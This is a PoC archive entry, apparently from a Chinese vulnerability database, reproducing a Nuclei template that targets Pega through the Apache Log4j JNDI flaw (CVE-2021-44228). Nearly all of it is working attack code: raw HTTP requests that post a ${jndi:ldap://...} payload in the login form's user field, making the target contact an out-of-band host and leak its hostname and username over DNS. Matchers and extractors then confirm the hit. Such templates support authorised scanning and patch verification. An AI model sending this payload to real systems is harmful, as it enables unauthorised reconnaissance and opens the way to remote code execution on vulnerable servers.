---
title: 'pega-log4j-rce: Pega - Remote Code Execution (Apache Log4j)'
cve: ''
severity: 高危
type: ''
vendor: pega
product: Pega
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/pega-log4j-rce.yaml
biupoc_url: https://poc.biu.life/ti/s6jh1ig462IiVaxUJ-zoP84KCVNr4qOOn2oIoT4ebZ_KHoJyIz1FX5z0rnNajPqpe80jtUnJ92zcoyk1eloWldv9DF9_mQyt4ssNR_vy4Q
references:
- https://pentest-tools.com/vulnerabilities-exploits/pega-remote-code-execution-apache-log4j_22819
- https://forums.pega.com/t/pega-on-premises-apache-log4j-zero-day-vulnerability/1989
- https://www.pega.com/trust/security-bulletins
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/pega-log4j-rce.yaml
- https://support.pega.com/support-doc/security-advisory-apache-log4j-jndi-zero-day-vulnerability
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.6.8
- https://cve.imfht.com/poc_detail/e3a298bf9caabd8fe0077db65bbdd11d7c576223
---

# pega-log4j-rce: Pega - Remote Code Execution (Apache Log4j)

> 数据来源：[BiuPoC](https://poc.biu.life/ti/s6jh1ig462IiVaxUJ-zoP84KCVNr4qOOn2oIoT4ebZ_KHoJyIz1FX5z0rnNajPqpe80jtUnJ92zcoyk1eloWldv9DF9_mQyt4ssNR_vy4Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Pega
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Pega is susceptible to Log4j JNDI remote code execution. Pega provides a powerful low-code platform that empowers the world's leading enterprises to Build for Change.

## PoC

```yaml
id: pega-log4j-rce

info:
  name: Pega - Remote Code Execution (Apache Log4j)
  author: shaikhyaser
  severity: critical
  description: |
    Pega is susceptible to Log4j JNDI remote code execution. Pega provides a powerful low-code platform that empowers the world's leading enterprises to Build for Change.
  reference:
    - https://docs.pega.com/security-advisory/security-advisory-apache-log4j-zero-day-vulnerability
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cve-id: CVE-2021-44228
    cwe-id: CWE-77
    cpe: cpe:2.3:a:pega:platform:*:*:*:*:*:*:*:*
  metadata:
    max-request: 2
    shodan-query: title:"Pega"
    product: platform
    vendor: pega
  tags: cve,cve2021,rce,jndi,log4j,pega,oast,kev,vuln
variables:
  rand1: '{{rand_int(111, 999)}}'
  rand2: '{{rand_int(111, 999)}}'
  str: "{{rand_base(5)}}"

http:
  - raw:
      - |
        GET /prweb/ HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded
      - |
        POST {{location}} HTTP/1.1
        Host: {{Hostname}}
        Origin: {{RootURL}}
        Referer: {{location}}
        Content-Type: application/x-www-form-urlencoded

        pzAuth=guest&UserIdentifier=${jndi:ldap://${:-{{rand1}}}${:-{{rand2}}}.${hostName}.username.{{interactsh-url}}/{{str}}}&Password=a&pyActivity%3DCode-Security.Login=&lockScreenID=&lockScreenPassword=&newPassword=&confirmNewPassword=

    matchers-condition: and
    matchers:
      - type: word
        part: interactsh_protocol # Confirms the DNS Interaction
        words:
          - "dns"

      - type: regex
        part: interactsh_request
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'

    extractors:
      - type: kval
        kval:
          - interactsh_ip

      - type: regex
        part: interactsh_request
        group: 2
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'

      - type: regex
        part: interactsh_request
        group: 1
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'

      - type: kval
        name: location
        part: header_1
        kval:
          - location
        internal: true
# digest: 4a0a0047304502200a59573de9667039ce51ccb27dc58d76cc054feb4dd14eaa59640485a17b8a9e022100d55f7ea547a7cae04669770d99595d5c23ad99467ef2758cbacf992c5babcd32:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_pega-log4j-rce-pega-remote-code-execution-apache-log4j.yaml`](../../pocs/2025/2025_pega-log4j-rce-pega-remote-code-execution-apache-log4j.yaml)


## 参考链接

- https://pentest-tools.com/vulnerabilities-exploits/pega-remote-code-execution-apache-log4j_22819
- https://forums.pega.com/t/pega-on-premises-apache-log4j-zero-day-vulnerability/1989
- https://www.pega.com/trust/security-bulletins
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/pega-log4j-rce.yaml
- https://support.pega.com/support-doc/security-advisory-apache-log4j-jndi-zero-day-vulnerability
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.6.8
- https://cve.imfht.com/poc_detail/e3a298bf9caabd8fe0077db65bbdd11d7c576223
